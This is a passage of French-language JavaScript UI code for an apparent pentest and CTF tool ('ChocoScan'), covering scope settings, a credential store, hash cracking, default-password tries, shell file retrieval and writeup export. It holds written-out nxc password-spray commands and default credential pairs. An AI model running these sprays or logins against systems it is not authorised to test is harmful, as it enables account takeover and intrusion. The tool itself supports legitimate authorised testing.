              h("button", { class: "ghost small", title: "Supprimer", onclick: async () => { await api(`/api/workspaces/${S.ws}/loot/file?file=${encodeURIComponent(f.name)}`, { method: "DELETE" }); refresh(); } }, "✕"))))))
        : h("p", { class: "muted small" }, "Aucun fichier rapatrié pour l'instant."));
    } catch (e) { list.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  const grab = async (text) => {
    if (!text.trim()) { result.replaceChildren(h("p", { class: "muted" }, "Rien à décoder : lance la commande dans le shell d'abord.")); return; }
    try {
      const { saved, errors } = await api(`/api/workspaces/${S.ws}/loot/grab`, { method: "POST", body: { text } });
      result.replaceChildren(
        ...saved.map((f) => h("p", { class: "hint small" }, `✓ ${f.name} (${(f.size / 1024).toFixed(1)} Ko) rangé dans loot/`)),
        ...errors.map((f) => h("p", { class: "error small" }, `✗ ${f.name} : ${f.error}`)));
      refresh();
    } catch (e) { result.replaceChildren(h("p", { class: "error" }, e.message)); }
  };
  const pasted = h("textarea", { rows: 4, placeholder: "…ou colle ici la sortie contenant le bloc (si le shell n'est pas dans cette console)." });
  refresh();

  return h("div", { class: "panel" }, h("h3", {}, "Rapatrier un fichier"),
    h("p", { class: "hint small" }, "Fait revenir un fichier de la cible (base SQLite, keytab, .env binaire) par la console du shell, sans ouvrir de port. La cible encode le fichier en base64 ; ChocoScan le décode et le range dans loot/. Pour des fichiers de quelques Mo au plus."),
    h("div", { class: "row left" }, h("label", { class: "grow" }, "Chemin sur la cible", path)),
    cmdBox,
    h("div", { class: "row left" },
      h("button", { onclick: () => grab(consoleText()), title: "Décode le bloc présent dans la console du shell sélectionné" }, "Récupérer depuis la console"),
      h("button", { class: "ghost", onclick: () => grab(pasted.value) }, "Décoder le texte collé")),
    pasted,
    result,
    h("h4", {}, "Fichiers rapatriés"),
    list);
}

async function dlLoot(name) {
  try {
    const res = await fetch(`/api/workspaces/${S.ws}/loot/file?file=${encodeURIComponent(name)}`, { headers: { "X-Token": TOKEN } });
    if (!res.ok) throw new Error((await res.json().catch(() => ({}))).detail || res.statusText);
    const blob = await res.blob();
    const a = h("a", { href: URL.createObjectURL(blob), download: name }); a.click();
    setTimeout(() => URL.revokeObjectURL(a.href), 10000);
  } catch (e) { toast(e.message, true); }
}

// Service nmap -> outil de mots de passe par défaut (variable de port à préremplir).
const DEFAULTCREDS_BY_SERVICE = {
  ssh: { tool: "defaultcreds-ssh", port: "ssh_port" },
  ftp: { tool: "defaultcreds-ftp", port: "ftp_port" }, "ftp-data": { tool: "defaultcreds-ftp", port: "ftp_port" },
  mysql: { tool: "defaultcreds-mysql", port: "db_port" },
  postgresql: { tool: "defaultcreds-postgres", port: "pg_port" },
  "ms-sql-s": { tool: "defaultcreds-mssql", port: "mssql_port" }, "ms-sql2000": { tool: "defaultcreds-mssql", port: "mssql_port" },
  vnc: { tool: "defaultcreds-vnc", port: "vnc_port" },
  redis: { tool: "defaultcreds-redis", port: "redis_port" },
};

// Bouton « mots de passe par défaut », si ce service en a une liste connue (pas une
// attaque par force brute : une petite liste de classiques, cf. chocoscan/defaultcreds.py).
function defaultCredsButton(s) {
  const prod = `${s.product || ""} ${s.name || ""}`.toLowerCase();
  if (prod.includes("tomcat") || prod.includes("coyote")) {
    const tool = S.reg.tools.find((t) => t.id === "defaultcreds-tomcat");
    if (!tool) return null;
    return h("button", { class: "ghost small", title: "Essayer les identifiants par défaut du Tomcat Manager (tomcat:s3cret, admin:admin…)",
      onclick: () => runDialog(tool, { url: `http://${s.host}:${s.port}/manager/html` }) }, "🔑 Défaut");
  }
  const kind = DEFAULTCREDS_BY_SERVICE[(s.name || "").toLowerCase()];
  if (!kind) return null;
  const tool = S.reg.tools.find((t) => t.id === kind.tool);
  if (!tool) return null;
  return h("button", { class: "ghost small", title: "Essayer une petite liste de mots de passe par défaut connus pour ce service",
    onclick: () => runDialog(tool, { target: s.host, [kind.port]: String(s.port) }) }, "🔑 Défaut");
}

function workspaceBlock() {
  const st = S.state;
  const ws = S.ws;
  const notes = h("textarea", { rows: 10, placeholder: "Notes libres : pistes, flags… (les identifiants ont leur onglet)" });
  notes.value = st.notes;
  notes.oninput = () => { clearTimeout(notes._t); notes._t = setTimeout(() => {
    const text = notes.value;
    api(`/api/workspaces/${ws}`, { method: "PATCH", body: { notes: text } })
      .then(() => { if (S.ws === ws && S.state) S.state.notes = text; notes._base = text; toast("Notes enregistrées"); })
      .catch((e) => toast(e.message, true)); }, 800); };

  const domain = h("input", { value: st.domain, placeholder: "box.htb" });
  const scope = h("input", { value: st.scope.join(", ") });
  const exclude = h("input", { value: (st.exclude || []).join(", "), placeholder: "admin.site.com, 10.0.0.5" });
  const header = h("input", { value: st.header || "", placeholder: "X-Bug-Bounty: ton_pseudo" });
  const rate = h("input", { type: "number", min: 0, step: "0.5", value: st.rate_limit || "", placeholder: "aucun", size: 6 });
  const list = (v) => v.split(",").map((s) => s.trim()).filter(Boolean);
  const save = async () => {
    try {
      await api(`/api/workspaces/${ws}`, { method: "PATCH", body: {
        domain: domain.value.trim(), scope: list(scope.value), exclude: list(exclude.value), header: header.value.trim(),
        rate_limit: Number(rate.value) || 0 } });
      toast("Workspace mis à jour"); await refreshState();
    } catch (e) { toast(e.message, true); }
  };
  const exportMd = async () => {
    try {
      const md = await api(`/api/workspaces/${S.ws}/report.md`);
      triggerBlobDownload(new Blob([md], { type: "text/markdown" }), `${S.ws}.md`);
    } catch (e) { toast(e.message, true); }
  };

  return h("div", {},
    h("div", { class: "panel" }, h("h3", {}, "Cible"),
      h("div", { class: "row left" }, h("label", {}, "Domaine", domain), h("label", { class: "grow" }, "Scope", scope),
        h("button", { onclick: save }, "Enregistrer")),
      h("div", { class: "row left" }, h("label", { class: "grow" }, "Exclus du scope (règles du programme)", exclude),
        h("label", { class: "grow" }, "En-tête ajouté aux requêtes web", header),
        h("label", { title: "Mode bug bounty : chaque outil est ralenti à ce débit (jamais accéléré)" }, "Débit max (req/s)", rate)),
      h("p", { class: "muted small" }, "Un domaine du scope couvre ses sous-domaines (*.site.com s'écrit site.com). Les exclusions passent avant : un outil visant un hôte exclu est refusé, et ses résultats sont ignorés."),
      h("div", { class: "row left" },
        h("button", { class: "ghost small", onclick: scopeImportDialog }, "📥 Importer le scope d'un programme"), burpButton())),
    missionPanel(),
    bountyLists(st),
    h("div", { class: "panel" }, h("h3", {}, `Services (${st.services.length})`),
      st.services.length ? h("table", {}, h("tr", {}, ["Hôte", "Port", "Service", "Version", ""].map((c) => h("th", {}, c))),
        st.services.map((s) => h("tr", {}, h("td", {}, s.host), h("td", {}, `${s.port}/${s.protocol}`),
          h("td", {}, s.name), h("td", {}, `${s.product} ${s.version}`), h("td", {}, defaultCredsButton(s)))))
        : h("p", { class: "muted" }, "Lance un scan Nmap pour remplir cette liste.")),
    st.urls.length ? h("div", { class: "panel" }, h("h3", {}, "URLs"),
      h("ul", {}, st.urls.map((u) => h("li", {}, h("a", { href: u, target: "_blank", rel: "noreferrer" }, u))))) : null,
    findingsBlock([...new Set(st.findings.map((f) => f.source))]),
    h("div", { class: "panel" }, h("h3", {}, "Notes"), notes),
    h("div", { class: "row left" }, h("button", { onclick: exportMd }, "Exporter l'état en Markdown"),
      h("button", { class: "ghost", onclick: sessionsDialog, title: "Point de reprise complet, à recharger plus tard (ou sur un autre PC)" }, "💾 Sauvegarder la session"),
      h("span", { class: "muted small" }, "Pour un writeup HTB ou une trame de rapport de pentest : onglet « Journal & writeup ».")));
}

function bountyLists(st) {
  if (!st.subdomains.length && !st.endpoint_count) return null;
  const box = h("div", { class: "panel" });
  const results = h("ul", { class: "endpoints mono small" });
  const q = h("input", { placeholder: "Filtrer les URLs (ex : ?id=, .js, /api/)…" });
  const load = async () => {
    try {
      const r = await api(`/api/workspaces/${S.ws}/endpoints?limit=300&q=${encodeURIComponent(q.value)}`);
      results.replaceChildren(...r.items.map((u) => h("li", {}, h("a", { href: u, target: "_blank", rel: "noreferrer" }, u))),
        ...(r.total > r.items.length ? [h("li", { class: "muted" }, `… ${r.total - r.items.length} autre(s) : filtre ou télécharge la liste`)] : []));
    } catch (e) { toast(e.message, true); }
  };
  q.oninput = () => { clearTimeout(q._t); q._t = setTimeout(load, 300); };
  const dl = (kind) => h("button", { class: "ghost small", onclick: () => download(`/api/workspaces/${S.ws}/files/${kind}`, `${S.ws}-${kind}.txt`) }, `⬇ ${kind}.txt`);
  box.append(...[h("h3", {}, `Sous-domaines (${st.subdomains.length}) et URLs collectées (${st.endpoint_count || 0})`),
    h("div", { class: "row left" }, dl("subdomains"), dl("urls"), dl("endpoints"),
      h("span", { class: "muted small" }, "Listes prêtes pour tes propres outils (toujours dans le scope).")),
    st.subdomains.length ? h("details", {}, h("summary", {}, "Sous-domaines"),
      h("ul", { class: "mono small" }, st.subdomains.slice(0, 500).map((x) => h("li", {}, x)))) : null,
    st.endpoint_count ? h("div", {}, q, results) : null].filter(Boolean));
  if (st.endpoint_count) load();
  return box;
}

// ── Identifiants ──────────────────────────────────────────────────────────────
const KINDS = ["mot de passe", "hash NTLM", "hash AS-REP", "hash Kerberoast", "hash NetNTLMv2", "hash", "clé SSH", "clé AWS", "token", "autre"];

const ACCESS_LABEL = { admin: "administrateur", ok: "ouvert", partial: "mdp bon, refusé", change: "à changer", no: "refusé", locked: "verrouillé" };
function accessBadges(c) {
  const entries = Object.entries(c.access || {});
  if (!entries.length) return null;
  return h("div", { class: "access-badges" }, entries.map(([where, r]) =>
    h("span", { class: `badge access-r access-r-${r}`, title: ACCESS_LABEL[r] || r }, where)));
}

async function testEverywhere(c) {
  const pb = S.reg.playbooks.find((p) => p.id === "reuse-creds");
  if (!pb) return toast("Playbook « reuse-creds » introuvable", true);
  if (running()) return toast("Un playbook tourne déjà", true);
  try {
    const run = await api(`/api/workspaces/${S.ws}/playbooks/reuse-creds?cred_id=${encodeURIComponent(c.id)}`, { method: "POST" });
    upsertRun(run); toast("Test lancé, voir l'avancement dans les playbooks"); goTab("playbooks");
  } catch (e) { toast(e.message, true); }
}

async function crackCred(c, all = false) {
  try {
    const r = await api(`/api/workspaces/${S.ws}/creds/${c.id}/hashfile`, { method: "POST", body: { all } });
    const toolId = r.mode ? "hashcat" : "john-hash";
    const tool = S.reg.tools.find((t) => t.id === toolId);
    if (!tool) return toast(`Outil ${toolId} introuvable`, true);
    toast(r.mode ? `${r.label} : hashcat -m ${r.mode}${r.count > 1 ? ` (${r.count} hashes)` : ""}`
                 : `${r.label} : pas de mode hashcat pour ce hash, john avec une wordlist`);
    if (!tool.installed) toast(`${tool.needs} n'est pas installé : la commande reste copiable`, true);
    runDialog(tool, r.mode ? { hash_mode: r.mode, hashfile: r.path } : { hashfile: r.path });
  } catch (e) { toast(e.message, true); }
}

function crackLoot(f) {
  const tool = S.reg.tools.find((t) => t.id === "crack-file");
  if (!tool) return toast("Outil crack-file introuvable", true);
  if (!tool.installed) toast("john n'est pas installé : la commande reste copiable", true);
  runDialog(tool, { loot_file: f.path });
}
const VALID_LABEL = (v) => (v === true ? "valide" : v === false ? "invalide" : "pas testé");
const CR = { edit: null, show: new Set() };

async function saveCred(body) {
  try { await api(`/api/workspaces/${S.ws}/creds`, { method: "POST", body }); CR.edit = null; await refreshState(); }
  catch (e) { toast(e.message, true); }
}

async function download(path, filename) {
  try {
    const data = await api(path);
    const txt = typeof data === "string" ? data : JSON.stringify(data, null, 2);
    triggerBlobDownload(new Blob([txt], { type: typeof data === "string" ? "text/plain" : "application/json" }), filename);
  } catch (e) { toast(e.message, true); }
}

function credForm(c = {}) {
  const makeSecret = (isKey, val) => isKey
    ? h("textarea", { rows: 4, class: "mono", placeholder: "-----BEGIN OPENSSH PRIVATE KEY-----\n…", spellcheck: "false" }, val)
    : h("input", { value: val, placeholder: "mot de passe, hash, clé…", autocomplete: "off", spellcheck: "false" });
  const kindSel = h("select", {}, KINDS.map((k) => h("option", { value: k, selected: k === (c.kind || "mot de passe") }, k)));
  const f = {
    user: h("input", { value: c.user || "", placeholder: "admin, CORP\\jdoe", autocomplete: "off" }),
    secret: makeSecret((c.kind || "") === "clé SSH", c.secret || ""),
    kind: kindSel,
    service: h("input", { value: c.service || "", placeholder: "ssh, smb, web…" }),
    source: h("input", { value: c.source || "", placeholder: "config.php, kerberoast…" }),
  };
  const secretWrap = h("label", { class: "grow" }, "Secret", f.secret);
  kindSel.oninput = () => {
    const wantKey = kindSel.value === "clé SSH";
    const isArea = f.secret.tagName === "TEXTAREA";
    if (wantKey !== isArea) {
      const next = makeSecret(wantKey, f.secret.value);
      next._base = f.secret._base;               // un secret déjà tapé reste une saisie non enregistrée
      f.secret.replaceWith(next);
      f.secret = next;
    }
  };
  const submit = (e) => {
    e.preventDefault();
    saveCred({ id: c.id || "", user: f.user.value.trim(), secret: f.secret.value, kind: f.kind.value,
      service: f.service.value.trim(), source: f.source.value.trim(), valid: c.valid ?? null, note: c.note || "" });
  };
  return h("form", { class: "cred-form", onsubmit: submit },
    h("label", {}, "Utilisateur", f.user), secretWrap,
    h("label", {}, "Type", f.kind), h("label", {}, "Service", f.service), h("label", {}, "Trouvé dans", f.source),
    h("button", { type: "submit" }, c.id ? "Enregistrer" : "Ajouter"),
    c.id ? h("button", { type: "button", class: "ghost", onclick: () => { CR.edit = null; render(); } }, "Annuler") : null);
}

async function openSshKey(c) {
  const tool = S.reg.tools.find((t) => t.id === "ssh-key");
  if (!tool) return toast("Outil « ssh-key » introuvable", true);
  try {
    const r = await api(`/api/workspaces/${S.ws}/creds/${c.id}/keyfile`, { method: "POST" });
    runDialog(tool, { user: c.user || "", ssh_key: r.path });
  } catch (e) { toast(e.message, true); }
}

function openCredTool(toolId, extra) {
  const tool = S.reg.tools.find((t) => t.id === toolId);
  if (!tool) return toast(`Outil « ${toolId} » introuvable`, true);
  runDialog(tool, extra);
}

function credsBlock() {
  const st = S.state;
  const creds = st.creds;
  const setValid = (c, v) => saveCred({ ...c, valid: v });
  const del = async (c) => {
    if (!confirmInline(c)) return;
    await api(`/api/workspaces/${S.ws}/creds/${c.id}`, { method: "DELETE" }); await refreshState();
  };
  const masked = (c) => (!c.secret ? "" : (CR.show.has(c.id) || c.kind === "autre" ? c.secret : "•".repeat(8)));
  const rows = creds.map((c) => CR.edit === c.id
    ? h("tr", {}, h("td", { colspan: 7 }, credForm(c)))
    : h("tr", { class: c.valid === false ? "cred-bad" : "" },
        h("td", {}, h("code", {}, c.user || "—"), c.user ? h("button", { class: "ghost small", title: "Copier l'utilisateur", onclick: () => copy(c.user) }, "⧉") : null),
        h("td", { class: "secret" }, h("code", { onclick: () => { CR.show.has(c.id) ? CR.show.delete(c.id) : CR.show.add(c.id); render(); }, title: "Afficher / masquer" }, masked(c) || "—"),
          c.secret ? h("button", { class: "ghost small", title: "Copier le secret", onclick: () => copy(c.secret) }, "⧉") : null),
        h("td", {}, h("span", { class: "badge" }, c.kind)),
        h("td", {}, c.service, accessBadges(c)), h("td", { class: "muted small" }, c.source,
          c.note ? h("div", { class: c.note.includes("cassé") ? "cracked" : "" }, c.note) : null),
        h("td", {}, h("select", { class: `valid v-${String(c.valid)}`, onchange: (e) => setValid(c, { "true": true, "false": false }[e.target.value] ?? null) },
          [[null, "pas testé"], [true, "valide"], [false, "invalide"]].map(([v, l]) => h("option", { value: String(v), selected: v === c.valid }, l)))),
        h("td", { class: "nowrap" },
          c.kind === "clé SSH" && c.secret ? h("button", { class: "small", title: "Écrire la clé (chmod 600) et ouvrir SSH", onclick: () => openSshKey(c) }, "SSH 🔑") : null,
          c.kind === "mot de passe" && c.valid !== false && c.user ? h("button", { class: "ghost small", title: "Ouvrir une session SSH interactive", onclick: () => openCredTool("ssh-client", { user: c.user }) }, "SSH") : null,
          c.kind === "mot de passe" && c.valid !== false && c.user ? h("button", { class: "ghost small", title: "Ouvrir une session Evil-WinRM", onclick: () => openCredTool("evil-winrm", { user: c.user, password: c.secret }) }, "WinRM") : null,
          (c.kind === "mot de passe" || c.kind === "hash NTLM") && c.user && c.valid !== false ? h("button", { class: "ghost small", title: "Tester cet identifiant sur chaque service ouvert (SMB, WinRM, LDAP, MSSQL, RDP, SSH, FTP)", onclick: () => testEverywhere(c) }, "Tester partout") : null,
          c.kind.includes("hash") ? h("button", { class: "small crack", title: "Casser avec hashcat (mode détecté)", onclick: () => crackCred(c) }, "Casser") : null,
          h("button", { class: "ghost small", title: "Copier utilisateur:secret", onclick: () => copy(`${c.user}:${c.secret}`) }, "u:s"),
          h("button", { class: "ghost small", title: "Modifier", onclick: () => { CR.edit = c.id; render(); } }, "✎"),
          h("button", { class: "ghost small danger-text", title: "Supprimer (2 clics)", onclick: () => del(c) }, "✕"))));

  const hashes = creds.some((c) => c.kind.includes("hash"));
  const exportBar = h("div", { class: "row left" },
    h("button", { class: "ghost small", onclick: () => download(`/api/workspaces/${S.ws}/creds/users.txt`, "users.txt") }, "users.txt"),
    h("button", { class: "ghost small", onclick: () => download(`/api/workspaces/${S.ws}/creds/passwords.txt`, "passwords.txt") }, "passwords.txt"),
    hashes ? h("button", { class: "ghost small", onclick: () => download(`/api/workspaces/${S.ws}/creds/hashes.txt`, "hashes.txt") }, "hashes.txt") : null,
    ...[...new Set(creds.filter((c) => c.kind.includes("hash") && !c.note.includes("cassé")).map((c) => c.kind))]
      .filter((k) => creds.filter((c) => c.kind === k).length > 1)
      .map((k) => h("button", { class: "small crack", onclick: () => crackCred(creds.find((c) => c.kind === k), true) }, `Casser tous les ${k}`)),
    h("span", { class: "muted small" }, "Les deux premiers sont alignés ligne à ligne (mots de passe pas marqués invalides)."));

  const t = S.state.target;
  const tips = [
    `nxc smb ${t} -u users.txt -p passwords.txt --no-bruteforce --continue-on-success`,
    `nxc ssh ${t} -u users.txt -p passwords.txt --no-bruteforce --continue-on-success`,
    `nxc winrm ${t} -u users.txt -p passwords.txt --no-bruteforce`,
    `nxc smb ${t} -u users.txt -p passwords.txt --continue-on-success   # spray croisé`,
  ];
  if (S.state.user_count) tips.push(`nxc smb ${t} -u ${S.state.users_file} -p 'MOT_DE_PASSE' --continue-on-success   # spray sur les ${S.state.user_count} utilisateurs trouvés`);
  return h("div", {},
    h("div", { class: "panel" }, h("h3", {}, "Ajouter un identifiant"), credForm()),
    st.mission ? vaultPanel() : null,
    usersPanel(),
    h("div", { class: "panel" }, h("h3", {}, `Identifiants (${creds.length})`),
      creds.length ? h("div", { class: "res-wrap" }, h("table", { class: "creds" },
        h("tr", {}, ["Utilisateur", "Secret", "Type", "Service", "Trouvé dans", "État", ""].map((x) => h("th", {}, x))), rows))
        : h("p", { class: "muted" }, "Rien pour l'instant. Note ici chaque identifiant trouvé (fichier de config, dump, crack…) : ils seront proposés dans les outils qui demandent un utilisateur et un mot de passe."),
      creds.length ? exportBar : null),
    creds.length ? h("div", { class: "panel" }, h("h3", {}, "Tester la réutilisation"),
      h("ul", { class: "cmds" }, tips.map((c) => h("li", {}, h("code", {}, c), h("button", { class: "ghost small", onclick: () => copy(c.split("   #")[0]) }, "Copier"))))) : null);
}

// ── Utilisateurs trouvés (kerbrute, rpcclient, nxc, enum4linux…) ─────────────
const SUSPICIOUS = /pass|pwd|mdp|mot de passe|temp|initial|default|\bpw\b/i;

function usersPanel() {
  const users = S.state.users;
  const add = h("input", { placeholder: "Ajouter : jdoe, asmith…", autocomplete: "off" });
  const submit = async (e) => {
    e.preventDefault();
    const names = add.value.split(/[\s,;]+/).filter(Boolean);
    if (!names.length) return;
    try { const r = await api(`/api/workspaces/${S.ws}/users`, { method: "POST", body: { names } }); toast(`${r.added} utilisateur(s) ajouté(s)`); await refreshState(); }
    catch (err) { toast(err.message, true); }
  };
  const del = async (u) => { await api(`/api/workspaces/${S.ws}/users/${encodeURIComponent(u.name)}`, { method: "DELETE" }); await refreshState(); };
  const sus = users.filter((u) => u.desc && SUSPICIOUS.test(u.desc));
  return h("div", { class: "panel" },
    h("h3", {}, `Utilisateurs trouvés (${users.length})`),
    sus.length ? h("p", { class: "hint warn-hint" }, `⚠ ${sus.length} description(s) qui parlent de mot de passe : `,
      ...sus.slice(0, 3).map((u) => h("span", {}, h("b", {}, u.name), ` « ${u.desc} » `))) : null,
    users.length ? h("div", { class: "chips" }, users.map((u) => h("span", {
        class: "chip" + (u.desc && SUSPICIOUS.test(u.desc) ? " sus" : ""), title: `${u.source}${u.desc ? " · " + u.desc : ""}` },
        u.name, u.desc ? h("span", { class: "muted small" }, " ✎") : null,
        h("button", { class: "chip-x", title: "Retirer", onclick: () => del(u) }, "×"))))
      : h("p", { class: "muted" }, "Remplie automatiquement par kerbrute, rpcclient, nxc --users / --rid-brute, enum4linux-ng et l'AS-REP roasting. Utilisée par défaut comme liste d'utilisateurs (AS-REP roasting, sprays…)."),
    h("form", { class: "row left", onsubmit: submit }, add, h("button", { type: "submit", class: "small" }, "Ajouter"),
      S.state.user_count ? h("button", { type: "button", class: "ghost small", onclick: () => download(`/api/workspaces/${S.ws}/creds/userlist.txt`, "users.txt") }, `users.txt (${S.state.user_count})`) : null,
      S.state.user_count ? h("button", { type: "button", class: "ghost small", title: S.state.users_file, onclick: () => copy(S.state.users_file) }, "Copier le chemin") : null));
}

function confirmInline(c) {
  // Double-clic de sécurité sans boîte de dialogue : 1er clic arme, 2e (dans les 3 s) supprime.
  if (confirmInline.armed === c.id) { confirmInline.armed = null; return true; }
  confirmInline.armed = c.id; toast(`Clique encore sur ✕ pour effacer ${c.user || "cet identifiant"}`);
  setTimeout(() => { if (confirmInline.armed === c.id) confirmInline.armed = null; }, 3000);
  return false;
}

// ── Journal de bord & writeup ─────────────────────────────────────────────────
const J_KINDS = {
  start: ["🚩", "Début"], job: ["▶", "Commande"], port: ["🔌", "Ports"], cred: ["🔑", "Identifiant"],
  cracked: ["🔓", "Mot de passe cassé"], user: ["👤", "Utilisateur"], vuln: ["⚠", "Vulnérabilité"],
  pin: ["📌", "Extrait"], note: ["📝", "Note"], foothold: ["🚪", "Accès obtenu"], privesc: ["👑", "Élévation"],
  flag: ["🏁", "Flag"],
};
const J_MANUAL = ["note", "foothold", "privesc", "vuln", "flag"];
const J_FILTERS = {
  "": ["Tout", null], mine: ["Mes entrées", ["note", "pin", "foothold", "privesc", "vuln", "flag"]],
  jobs: ["Commandes", ["job"]], found: ["Trouvailles", ["port", "cred", "cracked", "user", "vuln"]],
};
const J_PLACEHOLDER = {
  note: ["Ce que tu as compris, une piste…", "Détails, commande, extrait… (facultatif)"],
  foothold: ["Shell www-data via upload PHP", "Commande ou payload utilisé (facultatif)"],
  privesc: ["root via sudo vim", "Commande utilisée (facultatif)"],
  vuln: ["Upload sans contrôle d'extension", "Preuve, requête, extrait… (facultatif)"],
  flag: ["user.txt", "Valeur du flag"],
};
const J = { kind: "note", text: "", detail: "", phase: "", filter: "", style: "htb", flags: false,
  open: new Set(), edit: null, preview: null, showFlag: new Set() };

const jWhen = (ts) => {
  const d = new Date(ts * 1000), today = new Date().toDateString() === d.toDateString();
  const hm = d.toLocaleTimeString("fr-FR", { hour: "2-digit", minute: "2-digit" });
  return today ? hm : `${d.toLocaleDateString("fr-FR", { day: "2-digit", month: "2-digit" })} ${hm}`;
};

/** Lignes choisies dans la console : la sélection, sinon les lignes filtrées. */
function pickedLines() {
  const sel = window.getSelection();
  let text = "";
  if (sel && !sel.isCollapsed && $("#console").contains(sel.anchorNode)) text = sel.toString();
  else {
    const { out, total } = visibleLines();
    if (out.length < total) text = out.slice(0, 300).map(([l]) => l.plain).join("\n");
  }
  return text.replace(/\s+$/, "").slice(0, 50000);
}

function proofFromConsole() {
  if (!S.job) return toast("Sélectionne d'abord un job", true);
  const text = pickedLines();
  if (!text.trim()) return toast("Sélectionne dans la console les lignes qui prouvent le résultat", true);
  linkProof({ job: S.job, text });
}

async function pinConsole() {
  if (!S.job) return toast("Sélectionne d'abord un job", true);
  const text = pickedLines();
  if (!text.trim()) return toast("Sélectionne des lignes dans la console (ou filtre-la), puis épingle", true);
  try {
    await api(`/api/workspaces/${S.ws}/journal`, { method: "POST", body: { kind: "pin", job: S.job, detail: text } });
    toast("📌 Épinglé dans le journal"); await refreshState();
  } catch (e) { toast(e.message, true); }
}

async function addJournal() {
  if (!J.text.trim() && !J.detail.trim()) return toast("Écris au moins un titre", true);
  try {
    await api(`/api/workspaces/${S.ws}/journal`, { method: "POST",
      body: { kind: J.kind, text: J.text.trim(), detail: J.detail, phase: J.phase } });
    J.text = ""; J.detail = ""; toast("Ajouté au journal"); await refreshState();
  } catch (e) { toast(e.message, true); }
}

async function loadWriteup(style) {
  return api(`/api/workspaces/${S.ws}/writeup.md?style=${style}&flags=${J.flags}`);
}

function journalBlock() {
  const entries = [...(S.state.journal || [])].sort((a, b) => b.ts - a.ts);
  const phases = S.reg.phases;

  // ── Ajouter une entrée
  const kindSel = h("select", { onchange: (e) => { J.kind = e.target.value; render(); } },
    J_MANUAL.map((k) => h("option", { value: k, selected: k === J.kind }, `${J_KINDS[k][0]} ${J_KINDS[k][1]}`)));
  const phaseSel = h("select", { title: "Section du writeup", onchange: (e) => { J.phase = e.target.value; } },
    h("option", { value: "" }, J.kind === "foothold" ? "Phase : Accès initial" : J.kind === "privesc" ? "Phase : Post-exploitation" : "Phase : aucune"),
    Object.entries(phases).map(([id, label]) => h("option", { value: id, selected: id === J.phase }, label)));
  const [ph1, ph2] = J_PLACEHOLDER[J.kind];
  const text = h("input", { class: "grow j-text", "data-kept": true, value: J.text, placeholder: ph1, maxlength: 500, autocomplete: "off",
    oninput: (e) => { J.text = e.target.value; }, onkeydown: (e) => { if (e.key === "Enter") addJournal(); } });
  const detail = h("textarea", { "data-kept": true, rows: J.kind === "flag" ? 1 : 3, placeholder: ph2, spellcheck: "false",
    oninput: (e) => { J.detail = e.target.value; } });
  detail.value = J.detail;
  const quick = (kind, label, txt) => h("button", { class: "chip", onclick: () => {
    J.kind = kind; J.text = txt; render(); const t = $("#extra .j-text"); if (t) { t.focus(); t.select(); } } }, label);
  const addPanel = h("div", { class: "panel" }, h("h3", {}, "Ajouter au journal"),
    h("div", { class: "row left wrap" }, quick("foothold", "🚪 J'ai un shell", ""), quick("privesc", "👑 Je suis root / admin", ""),
      quick("flag", "🏁 user.txt", "user.txt"), quick("flag", "🏁 root.txt", "root.txt"), quick("vuln", "⚠ Vulnérabilité", "")),
    h("div", { class: "row left" }, kindSel, text, phaseSel),
    detail,
    h("div", { class: "row left" }, h("button", { onclick: addJournal }, "Ajouter"),
      h("span", { class: "muted small" }, "Astuce : sélectionne des lignes dans la console et clique sur « 📌 Épingler » pour garder une preuve.")));

  // ── Export
  const styleSeg = h("div", { class: "seg" }, [["htb", "Writeup HTB"], ["pentest", "Rapport de pentest"]].map(([id, label]) =>
    h("button", { class: `seg-btn${J.style === id ? " active ctf" : ""}`, onclick: () => { J.style = id; if (J.preview) J.preview = null; render(); } }, label)));
  const exportPanel = h("div", { class: "panel" }, h("h3", {}, "Exporter"),
    h("div", { class: "row left wrap" }, styleSeg,
      h("label", { class: "chk" }, h("input", { type: "checkbox", checked: J.flags, onchange: (e) => { J.flags = e.target.checked; J.preview = null; render(); } }), "Inclure les flags en clair"),
      h("div", { class: "grow" }),
      h("button", { class: "ghost", onclick: async () => {
        try { J.preview = J.preview ? null : await loadWriteup(J.style); render(); } catch (e) { toast(e.message, true); } } }, J.preview ? "Fermer l'aperçu" : "Aperçu"),
      h("button", { class: "ghost", onclick: async () => { try { copy(await loadWriteup(J.style)); } catch (e) { toast(e.message, true); } } }, "Copier"),
      h("button", { onclick: () => download(`/api/workspaces/${S.ws}/writeup.md?style=${J.style}&flags=${J.flags}`,
        `${S.ws}-${J.style === "htb" ? "writeup" : "rapport"}.md`) }, "Télécharger .md")),
    h("p", { class: "muted small" }, J.style === "htb"
      ? "Résumé, puis une section par phase avec les commandes exactes, les extraits épinglés et tes notes, les flags et la chronologie."
      : "Périmètre, synthèse, constats (CVE confirmées, mots de passe faibles, descriptions piégées, vulnérabilités notées) avec recommandations, déroulé technique et annexes."),
    J.preview ? h("pre", { class: "preview j-preview" }, J.preview) : null);

  // ── Chronologie
  const want = J_FILTERS[J.filter][1];
  const shown = entries.filter((e) => !want || want.includes(e.kind));
  const filters = h("div", { class: "row left wrap" }, Object.entries(J_FILTERS).map(([id, [label]]) =>
    h("button", { class: `chip${J.filter === id ? " on" : ""}`, onclick: () => { J.filter = id; render(); } }, label)),
    h("div", { class: "grow" }), h("span", { class: "muted small" }, `${shown.length} entrée(s)`));

  const del = async (e) => {
    if (!confirmInline({ id: e.id, user: "cette entrée" })) return;
    await api(`/api/workspaces/${S.ws}/journal/${e.id}`, { method: "DELETE" }); await refreshState();
  };
  const saveEdit = async (e, t, d) => {
    try { await api(`/api/workspaces/${S.ws}/journal/${e.id}`, { method: "PATCH", body: { text: t, detail: d } }); J.edit = null; await refreshState(); }
    catch (err) { toast(err.message, true); }
  };
  const item = (e) => {
    const [icon, label] = J_KINDS[e.kind] || ["•", e.kind];
    if (J.edit === e.id) {
      const t = h("input", { value: e.text, class: "grow" });
      const d = h("textarea", { rows: 4 }); d.value = e.detail;
      return h("li", { class: `j-item k-${e.kind}` }, h("span", { class: "j-time" }, jWhen(e.ts)),
        h("div", { class: "grow" }, h("div", { class: "row left" }, t), d,
          h("div", { class: "row left" }, h("button", { class: "small", onclick: () => saveEdit(e, t.value, d.value) }, "Enregistrer"),
            h("button", { class: "small ghost", onclick: () => { J.edit = null; render(); } }, "Annuler"))));
    }
    const long = e.detail && e.detail.split("\n").length > 8;
    const open = J.open.has(e.id);
    let detail = null;
    if (e.kind === "flag" && e.detail) {
      const vis = J.showFlag.has(e.id);
      detail = h("code", { class: "j-flag", title: "Afficher / masquer", onclick: () => { vis ? J.showFlag.delete(e.id) : J.showFlag.add(e.id); render(); } },
